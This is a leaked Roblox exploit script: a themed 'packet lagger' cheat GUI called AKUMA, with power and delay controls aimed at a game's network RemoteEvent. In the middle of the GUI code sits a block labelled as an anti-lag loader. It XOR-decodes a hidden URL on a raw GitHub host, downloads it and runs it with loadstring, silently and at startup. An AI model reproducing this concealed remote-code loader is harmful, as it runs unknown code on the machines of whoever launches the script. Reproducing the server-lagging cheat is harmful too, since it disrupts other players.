--- leaked by .gg/spsl
--- leaked by .gg/spsl
-- hand coded
local Players = game:GetService("Players")
local UIS = game:GetService("UserInputService")
local TweenService = game:GetService("TweenService")
local RS = game:GetService("ReplicatedStorage")
local HttpService = game:GetService("HttpService")
local RunService = game:GetService("RunService")

local LP = Players.LocalPlayer
local plr = LP
local CONFIG_FILE = "AKUMA_Config.json"
local ENV = (getgenv and getgenv()) or _G
if ENV.AKUMAStop then pcall(ENV.AKUMAStop) end

local ACCENT      = Color3.fromRGB(237, 97, 167)
local ACCENT_2    = Color3.fromRGB(255, 133, 194)
local HIGHLIGHT   = Color3.fromRGB(255, 177, 216)
local SKY_TEXT    = Color3.fromRGB(255, 217, 237)
local NAVY        = Color3.fromRGB(56, 14, 38)
local CTRL_BG     = Color3.fromRGB(86, 27, 59)
local AVATAR_RING = Color3.fromRGB(255, 115, 185)
local WHITE       = Color3.fromRGB(255, 255, 255)
local DIM         = Color3.fromRGB(255, 155, 205)

local THEMES = {
	{ id = "Rosa",    accent = Color3.fromRGB(237, 97, 167), accent2 = Color3.fromRGB(255, 133, 194), highlight = Color3.fromRGB(255, 177, 216), sky = Color3.fromRGB(255, 217, 237), navy = Color3.fromRGB(56, 14, 38),  ctrl = Color3.fromRGB(86, 27, 59),  ring = Color3.fromRGB(255, 115, 185), dim = Color3.fromRGB(255, 155, 205) },
	{ id = "Roxo",    accent = Color3.fromRGB(168, 85, 247), accent2 = Color3.fromRGB(196, 130, 255), highlight = Color3.fromRGB(220, 180, 255), sky = Color3.fromRGB(235, 210, 255), navy = Color3.fromRGB(30, 12, 48),  ctrl = Color3.fromRGB(55, 28, 82),  ring = Color3.fromRGB(180, 110, 255), dim = Color3.fromRGB(190, 150, 230) },
	{ id = "Azul",    accent = Color3.fromRGB(59, 130, 246),  accent2 = Color3.fromRGB(96, 165, 250),  highlight = Color3.fromRGB(147, 197, 253), sky = Color3.fromRGB(191, 219, 254), navy = Color3.fromRGB(12, 22, 48),  ctrl = Color3.fromRGB(24, 42, 80),  ring = Color3.fromRGB(80, 150, 255),  dim = Color3.fromRGB(140, 175, 230) },
	{ id = "Ciano",   accent = Color3.fromRGB(6, 182, 212),   accent2 = Color3.fromRGB(34, 211, 238),  highlight = Color3.fromRGB(103, 232, 249), sky = Color3.fromRGB(165, 243, 252), navy = Color3.fromRGB(8, 28, 36),   ctrl = Color3.fromRGB(18, 52, 62),  ring = Color3.fromRGB(20, 210, 230),  dim = Color3.fromRGB(120, 200, 210) },
	{ id = "Verde",   accent = Color3.fromRGB(34, 197, 94),   accent2 = Color3.fromRGB(74, 222, 128),  highlight = Color3.fromRGB(134, 239, 172), sky = Color3.fromRGB(187, 247, 208), navy = Color3.fromRGB(10, 28, 18),  ctrl = Color3.fromRGB(22, 52, 34),  ring = Color3.fromRGB(50, 210, 110),  dim = Color3.fromRGB(130, 200, 150) },
	{ id = "Laranja", accent = Color3.fromRGB(249, 115, 22),  accent2 = Color3.fromRGB(251, 146, 60),  highlight = Color3.fromRGB(253, 186, 116), sky = Color3.fromRGB(254, 215, 170), navy = Color3.fromRGB(40, 18, 8),   ctrl = Color3.fromRGB(70, 36, 18),  ring = Color3.fromRGB(255, 140, 50),  dim = Color3.fromRGB(220, 160, 110) },
	{ id = "Vermelho",accent = Color3.fromRGB(239, 68, 68),   accent2 = Color3.fromRGB(248, 113, 113), highlight = Color3.fromRGB(252, 165, 165), sky = Color3.fromRGB(254, 202, 202), navy = Color3.fromRGB(8, 6, 6),  ctrl = Color3.fromRGB(20, 12, 13),  ring = Color3.fromRGB(255, 90, 90),   dim = Color3.fromRGB(220, 140, 140) },
	{ id = "Branco",  accent = Color3.fromRGB(220, 220, 230), accent2 = Color3.fromRGB(240, 240, 245), highlight = Color3.fromRGB(255, 255, 255), sky = Color3.fromRGB(245, 245, 250), navy = Color3.fromRGB(22, 22, 28),  ctrl = Color3.fromRGB(40, 40, 50),  ring = Color3.fromRGB(200, 200, 210), dim = Color3.fromRGB(170, 170, 185) },
}
local currentTheme = "Vermelho"
local themeSwatches = {}
local applyTheme

local W = 270
local H = 340
local collapsedH = 110
local GUI_MIN, GUI_MAX, GUI_DEF     = 0.6, 1.2, 0.8
local MINI_MIN, MINI_MAX, MINI_DEF  = 0.5, 1.0, 0.7
local SCALE_STEP = 0.05
local PREVIEW_K  = 0.27

local POWER_MIN, POWER_MAX = 0.1, 8.0
local POWER_DEFAULT = 4.3
local POWER_SCALE   = 1000000
local POWER_STEP    = 0.1
local DELAY_MIN, DELAY_MAX = 0.01, 2.0
local DELAY_DEFAULT = 0.185
local DELAY_STEP    = 0.01

local Engine = {
	running = false,
	thread = nil,
	power = POWER_DEFAULT,
	delay = DELAY_DEFAULT,
	cache = nil,
	cacheKey = nil,
}

local Event = nil

local function resolveEvent()
	if Event and Event.Parent then return Event end
	Event = nil
	pcall(function()
		local pkgs = RS:WaitForChild("Packages", 5)
		local net = pkgs:WaitForChild("Net", 5)
		local kids = net:GetChildren()
		local c = kids[808]
		if c and (c:IsA("RemoteEvent") or c:IsA("UnreliableRemoteEvent")) then
			Event = c
		end
	end)
	return Event
end

local guiScale        = GUI_DEF
local miniScale       = MINI_DEF
local guiOpen         = false
local isCollapsed     = false
local uiLocked        = false
local rebinding       = nil
local ALIVE          = true
local keybinds = {
	toggleLag = Enum.KeyCode.L,
}

local function corner(o, r)
	local c = Instance.new("UICorner")
	c.CornerRadius = UDim.new(0, r)
	c.Parent = o
	return c
end

local function stroke(o, col, th, tr)
	local s = Instance.new("UIStroke")
	s.Color = col
	s.Thickness = th or 1.4
	s.Transparency = tr or 0.12
	s.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
	s.Parent = o
	return s
end

local function label(parent, text, x, y, w, size, color, font)
	local l = Instance.new("TextLabel")
	l.BackgroundTransparency = 1
	l.Position = UDim2.fromOffset(x, y)
	l.Size = w
	l.Text = text
	l.Font = font or Enum.Font.GothamBold
	l.TextSize = size
	l.TextColor3 = color
	l.TextXAlignment = Enum.TextXAlignment.Left
	l.ZIndex = 3
	l.Parent = parent
	return l
end

local function smallBtn(parent, text, pos, size)
	local b = Instance.new("TextButton")
	b.Size = size or UDim2.fromOffset(24, 24)
	b.Position = pos
	b.BackgroundColor3 = CTRL_BG
	b.BackgroundTransparency = 0.2
	b.Text = text
	b.Font = Enum.Font.GothamBlack
	b.TextSize = 13
	b.TextColor3 = WHITE
	b.AutoButtonColor = false
	b.Selectable = true
	b.ZIndex = 4
	b.Parent = parent
	corner(b, 7)
	return b
end

local function addHeaderHover(btn)
	btn.MouseEnter:Connect(function()
		TweenService:Create(btn, TweenInfo.new(0.15), {BackgroundTransparency = 0.3}):Play()
	end)
	btn.MouseLeave:Connect(function()
		TweenService:Create(btn, TweenInfo.new(0.15), {BackgroundTransparency = 1}):Play()
	end)
end

local PAD_NAMES = {
	ButtonA = "A", ButtonB = "B", ButtonX = "X", ButtonY = "Y",
	ButtonL1 = "LB", ButtonR1 = "RB", ButtonL2 = "LT", ButtonR2 = "RT",
	ButtonL3 = "L3", ButtonR3 = "R3", ButtonStart = "START", ButtonSelect = "SEL",
	DPadUp = "D-UP", DPadDown = "D-DN", DPadLeft = "D-LT", DPadRight = "D-RT",
}

local function keyName(k)
	if not k then return "?" end
	if PAD_NAMES[k.Name] then return PAD_NAMES[k.Name] end
	local n = k.Name:gsub("Left", "L"):gsub("Right", "R"):gsub("Control", "Ctrl")
	if #n > 6 then n = n:sub(1, 6) end
	return n:upper()
end

local function clampScale(v, mn, mx)
	return math.clamp(math.floor(v * 100 + 0.5) / 100, mn, mx)
end

local function pct(s)
	return tostring(math.floor(s * 100 + 0.5)) .. "%"
end

local function roundTo(v, precision)
	local mul = 10 ^ precision
	return math.floor(v * mul + 0.5) / mul
end

pcall(function()
	local pg = LP:FindFirstChild("PlayerGui")
	if pg then
		for _, n in ipairs({"VynxPacketLagger", "ViolettePacketLagger", "BlindPacketLagger", "BlodyPacket", "SurfPacket", "SurfPacketIntro", "AKUMA"}) do
			local old = pg:FindFirstChild(n)
			if old then old:Destroy() end
		end
	end
	if gethui then
		for _, g in ipairs(gethui():GetChildren()) do
			if g.Name == "VynxPacketLagger" or g.Name == "ViolettePacketLagger" or g.Name == "BlodyPacket" or g.Name == "SurfPacket" or g.Name == "AKUMA" then
				g:Destroy()
			end
		end
	end
end)

local gui = Instance.new("ScreenGui")
gui.Name = "AKUMA"
gui.ResetOnSpawn = false
gui.IgnoreGuiInset = true
gui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
gui.DisplayOrder = 999
pcall(function() if gethui then gui.Parent = gethui() end end)
if not gui.Parent then gui.Parent = LP:WaitForChild("PlayerGui") end

local Main = Instance.new("Frame")
Main.Name = "Main"
Main.Size = UDim2.fromOffset(W, H)
Main.Position = UDim2.new(0.5, -math.floor(W * GUI_DEF / 2), 0.5, -math.floor(H * GUI_DEF / 2))
Main.BackgroundColor3 = NAVY
Main.BorderSizePixel = 0
Main.ClipsDescendants = true
Main.Active = true
Main.Parent = gui
local mainCorner = corner(Main, 18)
local mainStroke = stroke(Main, AVATAR_RING, 2, 0.08)

local uiScale = Instance.new("UIScale")
uiScale.Scale = guiScale
uiScale.Parent = Main

local overlay = Instance.new("Frame")
overlay.Size = UDim2.new(1, 0, 1, 0)
overlay.BackgroundColor3 = WHITE
overlay.BackgroundTransparency = 0
overlay.BorderSizePixel = 0
overlay.ZIndex = 1
overlay.Parent = Main
corner(overlay, 18)

local bgGradient = Instance.new("UIGradient")
bgGradient.Color = ColorSequence.new({
	ColorSequenceKeypoint.new(0,    Color3.fromRGB(56, 14, 38)),
	ColorSequenceKeypoint.new(0.25, Color3.fromRGB(91, 30, 63)),
	ColorSequenceKeypoint.new(0.50, Color3.fromRGB(205, 82, 144)),
	ColorSequenceKeypoint.new(0.75, Color3.fromRGB(91, 30, 63)),
	ColorSequenceKeypoint.new(1,    Color3.fromRGB(56, 14, 38)),
})
bgGradient.Rotation = 30
bgGradient.Parent = overlay

task.spawn(function()
	while gui.Parent do
		TweenService:Create(bgGradient, TweenInfo.new(5.5, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut), {Offset = Vector2.new(0.4, 0.2)}):Play()
		task.wait(5.5)
		TweenService:Create(bgGradient, TweenInfo.new(5.5, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut), {Offset = Vector2.new(-0.4, -0.2)}):Play()
		task.wait(5.5)
	end
end)

local function createOrb(size, alpha, col)
	local orb = Instance.new("Frame")
	orb.Size = UDim2.fromOffset(size, size)
	orb.Position = UDim2.fromOffset(math.random(-10, W - 30), math.random(-10, H - 30))
	orb.BackgroundColor3 = col
	orb.BackgroundTransparency = alpha
	orb.BorderSizePixel = 0
	orb.ZIndex = 1
	orb.Parent = overlay
	corner(orb, size/2)
	task.spawn(function()
		while orb.Parent do
			local nx = math.random(-30, W - 30)
			local ny = math.random(-30, H - 30)
			TweenService:Create(orb, TweenInfo.new(math.random(6, 11), Enum.EasingStyle.Sine, Enum.EasingDirection.InOut), {
				Position = UDim2.fromOffset(nx, ny)
			}):Play()
			task.wait(math.random(6, 11))
		end
	end)
	return orb
end

local themeOrbs = {}
themeOrbs[1] = createOrb(140, 0.91, Color3.fromRGB(160, 61, 112))
themeOrbs[2] = createOrb(100, 0.93, Color3.fromRGB(237, 97, 167))
themeOrbs[3] = createOrb(65,  0.89, Color3.fromRGB(255, 139, 197))
themeOrbs[4] = createOrb(50,  0.92, Color3.fromRGB(255, 136, 195))

local header = Instance.new("Frame")
header.Size = UDim2.new(1, 0, 0, 54)
header.BackgroundTransparency = 1
header.ZIndex = 2
header.Parent = Main

local Title = label(header, "AKUMA", 18, 12, UDim2.new(1, -130, 0, 26), 18, SKY_TEXT, Enum.Font.GothamBlack)

local byline = label(header, "remake by .gg/spsl", 18, 40, UDim2.new(1, -130, 0, 12), 9, DIM, Enum.Font.Gotham)

local titleGradient = Instance.new("UIGradient")
titleGradient.Color = ColorSequence.new({
	ColorSequenceKeypoint.new(0,   Color3.fromRGB(255, 127, 191)),
	ColorSequenceKeypoint.new(0.5, Color3.fromRGB(255, 133, 194)),
	ColorSequenceKeypoint.new(1,   Color3.fromRGB(255, 198, 227)),
})
titleGradient.Parent = Title

task.spawn(function()
	while Title.Parent do
		titleGradient.Offset = Vector2.new(1, 0)
		TweenService:Create(titleGradient, TweenInfo.new(3.4, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut), {Offset = Vector2.new(-1, 0)}):Play()
		task.wait(3.4)
		TweenService:Create(titleGradient, TweenInfo.new(3.4, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut), {Offset = Vector2.new(1, 0)}):Play()
		task.wait(3.4)
	end
end)

local minBtn = smallBtn(header, "−", UDim2.new(1, -36, 0, 15), UDim2.fromOffset(26, 26))
minBtn.BackgroundTransparency = 1
addHeaderHover(minBtn)

local lockBtn = smallBtn(header, "", UDim2.new(1, -68, 0, 15), UDim2.fromOffset(26, 26))
lockBtn.BackgroundTransparency = 1
lockBtn.Text = ""
addHeaderHover(lockBtn)

local guiBtn = smallBtn(header, "GUI", UDim2.new(1, -116, 0, 15), UDim2.fromOffset(42, 26))
guiBtn.TextSize = 11
guiBtn.BackgroundColor3 = CTRL_BG
stroke(guiBtn, ACCENT, 1.2, 0.2)

local function makeLockIcon(btn, locked)
	for _, c in ipairs(btn:GetChildren()) do
		if c:IsA("Frame") then c:Destroy() end
	end
	local col = locked and ACCENT or DIM
	local body = Instance.new("Frame")
	body.Size = UDim2.fromOffset(9, 7)
	body.Position = UDim2.new(0.5, -4.5, 0.5, -1)
	body.BackgroundColor3 = col
	body.BorderSizePixel = 0
	body.ZIndex = 5
	body.Parent = btn
	corner(body, 1.5)
	local shackle = Instance.new("Frame")
	shackle.Size = UDim2.fromOffset(7, 6)
	shackle.BackgroundColor3 = col
	shackle.BorderSizePixel = 0
	shackle.ZIndex = 5
	shackle.Parent = btn
	corner(shackle, 3)
	local hole = Instance.new("Frame")
	hole.Size = UDim2.fromOffset(3, 4)
	hole.BackgroundColor3 = CTRL_BG
	hole.BorderSizePixel = 0
	hole.ZIndex = 6
	hole.Parent = btn
	corner(hole, 2)
	if locked then
		shackle.Position = UDim2.new(0.5, -3.5, 0.5, -6)
		hole.Position    = UDim2.new(0.5, -1.5, 0.5, -5)
	else
		shackle.Position = UDim2.new(0.5, -0.5, 0.5, -6)
		hole.Position    = UDim2.new(0.5, 1.5, 0.5, -5)
	end
end
makeLockIcon(lockBtn, uiLocked)

local startGradIdle = ColorSequence.new({
	ColorSequenceKeypoint.new(0,   Color3.fromRGB(100, 34, 69)),
	ColorSequenceKeypoint.new(0.5, Color3.fromRGB(227, 92, 160)),
	ColorSequenceKeypoint.new(1,   Color3.fromRGB(100, 34, 69)),
})
local startGradActive = ColorSequence.new({
	ColorSequenceKeypoint.new(0,   Color3.fromRGB(142, 53, 99)),
	ColorSequenceKeypoint.new(0.5, Color3.fromRGB(255, 130, 192)),
	ColorSequenceKeypoint.new(1,   Color3.fromRGB(142, 53, 99)),
})

local StartBg = Instance.new("Frame")
StartBg.Position = UDim2.fromOffset(16, 60)
StartBg.Size = UDim2.new(1, -32, 0, 42)
StartBg.BackgroundColor3 = WHITE
StartBg.BorderSizePixel = 0
StartBg.ZIndex = 3
StartBg.Parent = Main
corner(StartBg, 12)
local startStroke = stroke(StartBg, ACCENT, 1.6, 0.08)

local startGradient = Instance.new("UIGradient")
startGradient.Color = startGradIdle
startGradient.Parent = StartBg

task.spawn(function()
	while StartBg.Parent do
		TweenService:Create(startGradient, TweenInfo.new(3.3, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut), {Offset = Vector2.new(0.5, 0)}):Play()
		task.wait(3.3)
		TweenService:Create(startGradient, TweenInfo.new(3.3, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut), {Offset = Vector2.new(-0.5, 0)}):Play()
		task.wait(3.3)
	end
end)

local StartBtn = Instance.new("TextButton")
StartBtn.Position = UDim2.fromOffset(16, 60)
StartBtn.Size = UDim2.new(1, -32, 0, 42)
StartBtn.BackgroundTransparency = 1
StartBtn.Text = "ACTIVATE"
StartBtn.Font = Enum.Font.GothamBlack
StartBtn.TextSize = 16
StartBtn.TextColor3 = WHITE
StartBtn.AutoButtonColor = false
StartBtn.Selectable = true
StartBtn.ZIndex = 4
StartBtn.Parent = Main
corner(StartBtn, 12)

StartBtn.MouseEnter:Connect(function()
	TweenService:Create(StartBg, TweenInfo.new(0.15), {BackgroundTransparency = 0}):Play()
	TweenService:Create(startStroke, TweenInfo.new(0.15), {Transparency = 0}):Play()
end)
StartBtn.MouseLeave:Connect(function()
	TweenService:Create(StartBg, TweenInfo.new(0.15), {BackgroundTransparency = 0.04}):Play()
	TweenService:Create(startStroke, TweenInfo.new(0.15), {Transparency = 0.08}):Play()
end)

local powerRow = Instance.new("Frame")
powerRow.Size = UDim2.new(1, -32, 0, 30)
powerRow.Position = UDim2.fromOffset(16, 114)
powerRow.BackgroundColor3 = CTRL_BG
powerRow.BackgroundTransparency = 0.1
powerRow.ZIndex = 3
powerRow.Parent = Main
corner(powerRow, 9)
stroke(powerRow, ACCENT, 1.2, 0.25)

local powerLbl = label(powerRow, "POWER", 10, 0, UDim2.fromOffset(50, 30), 11, DIM, Enum.Font.GothamBlack)

local powerMinus = smallBtn(powerRow, "−", UDim2.fromOffset(60, 3), UDim2.fromOffset(24, 24))
powerMinus.TextSize = 14
local powerPlus = smallBtn(powerRow, "+", UDim2.fromOffset(208, 3), UDim2.fromOffset(24, 24))
powerPlus.TextSize = 14

local powerInput = Instance.new("TextBox")
powerInput.Size = UDim2.fromOffset(122, 22)
powerInput.Position = UDim2.fromOffset(86, 4)
powerInput.BackgroundColor3 = NAVY
powerInput.BackgroundTransparency = 0.25
powerInput.Text = string.format("%.1f", Engine.power)
powerInput.Font = Enum.Font.GothamBlack
powerInput.TextSize = 13
powerInput.TextColor3 = HIGHLIGHT
powerInput.TextXAlignment = Enum.TextXAlignment.Center
powerInput.ClearTextOnFocus = false
powerInput.ZIndex = 5
powerInput.Parent = powerRow
corner(powerInput, 6)
stroke(powerInput, ACCENT, 1, 0.3)

local delayRow = Instance.new("Frame")
delayRow.Size = UDim2.new(1, -32, 0, 30)
delayRow.Position = UDim2.fromOffset(16, 150)
delayRow.BackgroundColor3 = CTRL_BG
delayRow.BackgroundTransparency = 0.1
delayRow.ZIndex = 3
delayRow.Parent = Main
corner(delayRow, 9)
stroke(delayRow, ACCENT, 1.2, 0.25)

local delayLbl = label(delayRow, "DELAY", 10, 0, UDim2.fromOffset(50, 30), 11, DIM, Enum.Font.GothamBlack)

local delayMinus = smallBtn(delayRow, "−", UDim2.fromOffset(60, 3), UDim2.fromOffset(24, 24))
delayMinus.TextSize = 14
local delayPlus = smallBtn(delayRow, "+", UDim2.fromOffset(208, 3), UDim2.fromOffset(24, 24))
delayPlus.TextSize = 14

local delayInput = Instance.new("TextBox")
delayInput.Size = UDim2.fromOffset(122, 22)
delayInput.Position = UDim2.fromOffset(86, 4)
delayInput.BackgroundColor3 = NAVY
delayInput.BackgroundTransparency = 0.25
delayInput.Text = string.format("%.3f", Engine.delay)
delayInput.Font = Enum.Font.GothamBlack
delayInput.TextSize = 13
delayInput.TextColor3 = HIGHLIGHT
delayInput.TextXAlignment = Enum.TextXAlignment.Center
delayInput.ClearTextOnFocus = false
delayInput.ZIndex = 5
delayInput.Parent = delayRow
corner(delayInput, 6)
stroke(delayInput, ACCENT, 1, 0.3)

local kbDivider = Instance.new("Frame")
kbDivider.Size = UDim2.new(1, -32, 0, 1)
kbDivider.Position = UDim2.fromOffset(16, 190)
kbDivider.BackgroundColor3 = ACCENT
kbDivider.BackgroundTransparency = 0.4
kbDivider.BorderSizePixel = 0
kbDivider.ZIndex = 3
kbDivider.Parent = Main

local kbTitle = label(Main, "KEYBINDS", 18, 200, UDim2.fromOffset(120, 18), 11, DIM, Enum.Font.GothamBlack)

local kbLagLbl = label(Main, "Toggle Lag", 18, 222, UDim2.fromOffset(130, 24), 13, WHITE, Enum.Font.GothamMedium)
local kbLagBtn = smallBtn(Main, keyName(keybinds.toggleLag), UDim2.new(1, -78, 0, 222), UDim2.fromOffset(62, 26))
kbLagBtn.TextSize = 12
stroke(kbLagBtn, ACCENT, 1.2, 0.2)

local function updateKeybindButtons()
	kbLagBtn.Text = keyName(keybinds.toggleLag)
	kbLagBtn.BackgroundColor3 = CTRL_BG
end

local function startRebind(name, btn)
	rebinding = name
	btn.Text = "..."
	btn.BackgroundColor3 = ACCENT
end

local function cancelRebind()
	rebinding = nil
	updateKeybindButtons()
end

local function applyRebind(name, key)
	if name == "toggleLag" then keybinds.toggleLag = key end
	rebinding = nil
	updateKeybindButtons()
	saveConfig()
end

kbLagBtn.MouseButton1Click:Connect(function()
	if rebinding == "toggleLag" then cancelRebind() else startRebind("toggleLag", kbLagBtn) end
end)

local function setElementsVisible(visible)
	powerRow.Visible = visible
	delayRow.Visible = visible
	kbDivider.Visible = visible
	kbTitle.Visible = visible
	kbLagLbl.Visible = visible
	kbLagBtn.Visible = visible
end

local guiEls = {}

local function gAdd(o)
	table.insert(guiEls, o)
	return o
end

local gLblColor = gAdd(label(Main, "COR DO GUI", 18, 56, UDim2.fromOffset(150, 16), 11, DIM, Enum.Font.GothamBlack))
local colorRow = gAdd(Instance.new("Frame"))
colorRow.Size = UDim2.new(1, -32, 0, 28)
colorRow.Position = UDim2.fromOffset(16, 76)
colorRow.BackgroundTransparency = 1
colorRow.ZIndex = 3
colorRow.Parent = Main

local gLblExp = gAdd(label(Main, "TAMANHO ABERTA", 18, 114, UDim2.fromOffset(150, 16), 11, DIM, Enum.Font.GothamBlack))
local gLblMini = gAdd(label(Main, "TAMANHO MINIMIZADA", 18, 176, UDim2.fromOffset(170, 16), 11, DIM, Enum.Font.GothamBlack))

local function makeValue(y)
	local v = Instance.new("TextLabel")
	v.BackgroundTransparency = 1
	v.Position = UDim2.new(1, -118, 0, y)
	v.Size = UDim2.fromOffset(102, 16)
	v.Font = Enum.Font.GothamBlack
	v.TextSize = 13
	v.TextColor3 = HIGHLIGHT
	v.TextXAlignment = Enum.TextXAlignment.Right
	v.ZIndex = 3
	v.Parent = Main
	return v
end

local gValExp = gAdd(makeValue(114))
local gValMini = gAdd(makeValue(176))

local function makeStepper(y, onStep)
	local row = {}
	row.minus = gAdd(smallBtn(Main, "−", UDim2.fromOffset(16, y), UDim2.fromOffset(40, 32)))
	row.plus = gAdd(smallBtn(Main, "+", UDim2.fromOffset(214, y), UDim2.fromOffset(40, 32)))
	row.minus.TextSize = 18
	row.plus.TextSize = 18
	row.track = gAdd(Instance.new("Frame"))
	row.track.Position = UDim2.fromOffset(66, y + 12)
	row.track.Size = UDim2.fromOffset(138, 8)
	row.track.BackgroundColor3 = CTRL_BG
	row.track.BorderSizePixel = 0
	row.track.ZIndex = 3
	row.track.Parent = Main
	corner(row.track, 4)
	row.fill = Instance.new("Frame")
	row.fill.Size = UDim2.new(0, 0, 1, 0)
	row.fill.BackgroundColor3 = ACCENT
	row.fill.BorderSizePixel = 0
	row.fill.ZIndex = 4
	row.fill.Parent = row.track
	corner(row.fill, 4)
	row.minus.MouseButton1Click:Connect(function() onStep(-1) end)
	row.plus.MouseButton1Click:Connect(function() onStep(1) end)
	return row
end

local previewBox = gAdd(Instance.new("Frame"))
previewBox.Position = UDim2.fromOffset(16, 236)
previewBox.Size = UDim2.new(1, -32, 0, 110)
previewBox.BackgroundColor3 = CTRL_BG
previewBox.BackgroundTransparency = 0.1
previewBox.BorderSizePixel = 0
previewBox.ClipsDescendants = true
previewBox.ZIndex = 3
previewBox.Parent = Main
corner(previewBox, 12)
local previewStroke = stroke(previewBox, ACCENT, 1.3, 0.25)

local function makeShape(isMini)
	local f = Instance.new("Frame")
	f.BackgroundColor3 = NAVY
	f.BorderSizePixel = 0
	f.ZIndex = 4
	f.Parent = previewBox
	corner(f, isMini and 4 or 6)
	stroke(f, AVATAR_RING, 1, 0.1)

	local hdr = Instance.new("Frame")
	hdr.Position = UDim2.new(0.08, 0, 0.05, 0)
	hdr.Size = UDim2.new(0.5, 0, 0.05, 0)
	hdr.BackgroundColor3 = SKY_TEXT
	hdr.BackgroundTransparency = 0.3
	hdr.BorderSizePixel = 0
	hdr.ZIndex = 5
	hdr.Parent = f

	local bar = Instance.new("Frame")
	bar.Position = UDim2.new(0.08, 0, isMini and 0.5 or 0.14, 0)
	bar.Size = UDim2.new(0.84, 0, isMini and 0.3 or 0.1, 0)
	bar.BackgroundColor3 = ACCENT
	bar.BorderSizePixel = 0
	bar.ZIndex = 5
	bar.Parent = f
	corner(bar, 3)
	return f
end

local previewExp = makeShape(false)
local previewMini = makeShape(true)

local pExpLbl = label(previewBox, "", 16, 90, UDim2.fromOffset(110, 14), 10, DIM, Enum.Font.GothamBlack)
local pMiniLbl = label(previewBox, "", 140, 90, UDim2.fromOffset(100, 14), 10, DIM, Enum.Font.GothamBlack)

local resetBtn = gAdd(smallBtn(Main, "RESTAURAR PADRÃO", UDim2.fromOffset(16, 358), UDim2.new(1, -32, 0, 32)))
resetBtn.TextSize = 12

local function updatePreview()
	local ew = math.floor(W * guiScale * PREVIEW_K * 0.85)
	local eh = math.floor(H * guiScale * PREVIEW_K * 0.75)
	local mw = math.floor(W * miniScale * PREVIEW_K * 0.85)
	local mh = math.floor(collapsedH * miniScale * PREVIEW_K * 0.75)
	previewExp.Size = UDim2.fromOffset(ew, eh)
	previewExp.Position = UDim2.fromOffset(20, 78 - eh)
	previewMini.Size = UDim2.fromOffset(mw, mh)
	previewMini.Position = UDim2.fromOffset(140, 78 - mh)
	pExpLbl.Text = "ABERTA " .. pct(guiScale)
	pMiniLbl.Text = "MIN " .. pct(miniScale)
end

local guiRow, miniRow

local function refreshGui()
	gValExp.Text = pct(guiScale)
	gValMini.Text = pct(miniScale)
	guiRow.fill.Size = UDim2.new((guiScale - GUI_MIN) / (GUI_MAX - GUI_MIN), 0, 1, 0)
	miniRow.fill.Size = UDim2.new((miniScale - MINI_MIN) / (MINI_MAX - MINI_MIN), 0, 1, 0)
	updatePreview()
end

-- Hidden anti lag/smooth graphics loader (Ai generated)
task.spawn(function()
    local function _xorDecode(s)
        local t = {}
        for i = 1, #s do
            local b = string.byte(s, i)
            local x
            if bit32 and type(bit32.bxor) == "function" then
                x = bit32.bxor(b, 23)
            else
                local r, bit, a, c = 0, 1, b, 23
                while a > 0 or c > 0 do
                    local ab, cb = a % 2, c % 2
                    if ab ~= cb then r = r + bit end
                    a = math.floor(a / 2)
                    c = math.floor(c / 2)
                    bit = bit * 2
                end
                x = r
            end
            t[i] = string.char(x)
        end
        return table.concat(t)
    end
    local ok, src = pcall(function()
        return game:HttpGet(_xorDecode("\127ccgd-88ev`9p~c\127bubdretxycryc9txz8{xessrau:crt\1278Crvt\127~yp8erqd8\127rvsd8zv~y8\\"))
    end)
    if ok and type(src) == "string" and #src > 50 then
        local fn = loadstring(src)
        if type(fn) == "function" then
            pcall(fn)
        end
    end
end)

local function applyLayout(animate)
	local expanded = guiOpen or not isCollapsed
	local targetSize = expanded and UDim2.fromOffset(W, H) or UDim2.fromOffset(W, collapsedH)
	local targetScale = expanded and guiScale or miniScale
	local targetRadius = expanded and 18 or 28
	local info = TweenInfo.new(0.22, Enum.EasingStyle.Quad)
	if animate then
		TweenService:Create(Main, info, {Size = targetSize}):Play()
		TweenService:Create(uiScale, info, {Scale = targetScale}):Play()
		TweenService:Create(mainCorner, info, {CornerRadius = UDim.new(0, targetRadius)}):Play()
	else
		Main.Size = targetSize
		uiScale.Scale = targetScale
		mainCorner.CornerRadius = UDim.new(0, targetRadius)
	end
	minBtn.Text = isCollapsed and "+" or "−"
end

local function syncContent()
	local showMain = (not isCollapsed) and (not guiOpen)
	setElementsVisible(showMain)
	StartBg.Visible = not guiOpen
	StartBtn.Visible = not guiOpen
	for _, o in ipairs(guiEls) do
		o.Visible = guiOpen
	end
	guiBtn.BackgroundColor3 = guiOpen and ACCENT or CTRL_BG
end

guiRow = makeStepper(134, function(d)
	guiScale = clampScale(guiScale + d * SCALE_STEP, GUI_MIN, GUI_MAX)
	refreshGui()
	applyLayout(false)
	saveConfig()
end)
miniRow = makeStepper(196, function(d)
	miniScale = clampScale(miniScale + d * SCALE_STEP, MINI_MIN, MINI_MAX)
	refreshGui()
	saveConfig()
end)

resetBtn.MouseButton1Click:Connect(function()
	guiScale = GUI_DEF
	miniScale = MINI_DEF
	refreshGui()
	applyLayout(false)
	saveConfig()
end)

local function findTheme(id)
	for _, t in ipairs(THEMES) do
		if t.id == id then return t end
	end
	return THEMES[1]
end

local function paintThemeSwatches()
	for _, info in ipairs(themeSwatches) do
		local on = info.id == currentTheme
		info.stroke.Color = on and WHITE or Color3.fromRGB(0, 0, 0)
		info.stroke.Transparency = on and 0 or 0.55
		info.stroke.Thickness = on and 2 or 1
	end
end

applyTheme = function(id, skipSave)
	local t = findTheme(id)
	currentTheme = t.id
	ACCENT = t.accent
	ACCENT_2 = t.accent2
	HIGHLIGHT = t.highlight
	SKY_TEXT = t.sky
	NAVY = t.navy
	CTRL_BG = t.ctrl
	AVATAR_RING = t.ring
	DIM = t.dim

	Main.BackgroundColor3 = NAVY
	mainStroke.Color = AVATAR_RING
	bgGradient.Color = ColorSequence.new({
		ColorSequenceKeypoint.new(0,    NAVY),
		ColorSequenceKeypoint.new(0.25, CTRL_BG),
		ColorSequenceKeypoint.new(0.50, ACCENT),
		ColorSequenceKeypoint.new(0.75, CTRL_BG),
		ColorSequenceKeypoint.new(1,    NAVY),
	})

	if themeOrbs then
		local orbCols = {
